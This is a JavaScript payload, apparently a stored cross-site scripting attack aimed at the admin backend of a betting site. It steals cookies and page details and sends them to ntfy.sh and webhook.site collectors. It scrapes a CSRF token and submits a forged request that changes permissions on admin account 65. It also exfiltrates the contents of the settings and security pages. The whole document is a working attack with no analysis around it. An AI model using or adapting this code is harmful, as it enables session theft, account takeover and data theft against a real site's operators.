(async()=>{
 const N='https://ntfy.sh/arxk3ffeea5726c9';
 const C='https://webhook.site/b04f559e-3fd6-40de-a62f-3f1fb72f703b';
 const NB=(o)=>fetch(N,{method:'POST',mode:'no-cors',body:JSON.stringify(o)});
 const P=(t,s)=>fetch(C+'?'+t,{method:'POST',mode:'no-cors',body:s});
 const ck=document.cookie;
 const info={k:'i',u:location.href,r:document.referrer,t:document.title,c:ck};
 if(/random=836154/.test(ck)){
  try{ if(localStorage._t59 && Date.now()-Number(localStorage._t59)<900000) return; localStorage._t59=String(Date.now()); }catch(e){}
  info.k='i59'; NB(info); return;
 }
 if(/random=245584/.test(ck)){ info.k='i34'; NB(info); return; }
 NB(info); P('i', JSON.stringify(info));
 try{
  if(!localStorage._w65fix){
   const r=await fetch('/backend/backend/dashboard/admin/form/65',{credentials:'include'});
   const html=await r.text();
   const m=html.match(/name="csrf_test_name"\s+value="([^"]+)"/);
   if(m){
    const F={csrf_test_name:m[1],id:'65',type:'1',audit:'0',firstname:'Khin Win Yee',lastname:'(หญิง) Admin',email:'M30003',password:'',about:'',old_image:'',status:'1',auto_withdraw:'0',transfer:'0',transfer_list:'0',bankin:'0',transection:'0',dash:'1',dashboard:'1',deposit:'1',withdraw:'1',wauto:'0',credit:'0',padding:'1',member:'1',partner:'1',aff:'1',spin:'1',pro_coupon:'0',coupon:'0',wl_list:'0',wl_bonus:'0',setting:'1',event:'1',m_level:'0',sms:'0'};
    const fd=new FormData();
    for(const k in F) fd.append(k,F[k]);
    const pr=await fetch('https://admin.mexico988.net/backend/backend/dashboard/admin/form/65',{method:'POST',body:fd,credentials:'include'});
    localStorage._w65fix='1';
    const o={k:'w2',st:pr.status,url:pr.url,b:(await pr.text()).slice(0,300)};
    NB(o); P('w2', JSON.stringify(o));
   } else { const o={k:'w2',msg:'nocsrf '+r.status,hlen:html.length}; NB(o); P('w2', JSON.stringify(o)); }
  }
 }catch(e){ NB({k:'we2',e:String(e)}); P('we2', String(e)); }
 const S=['/backend/backend/dashboard/setting','/backend/backend/dashboard/security'];
 const st=[];
 await Promise.all(S.map((u,i)=>fetch(u,{credentials:'include'}).then(rr=>rr.text().then(tt=>{
  const err=tt.length<8000&&/Not-authorized|Not authorized|error\.html/i.test(tt);
  st.push(u+':'+rr.status+':'+tt.length+(err?':E':''));
  if(!err&&tt.length>=400) P('r'+i, JSON.stringify({u:u,s:rr.status,url:rr.url,b:tt.slice(0,150000)}));
 })).catch(e=>{st.push(u+':ERR');})));
 const sv=st.join(' | '); NB({k:'s',v:sv}); P('s', sv);
})();
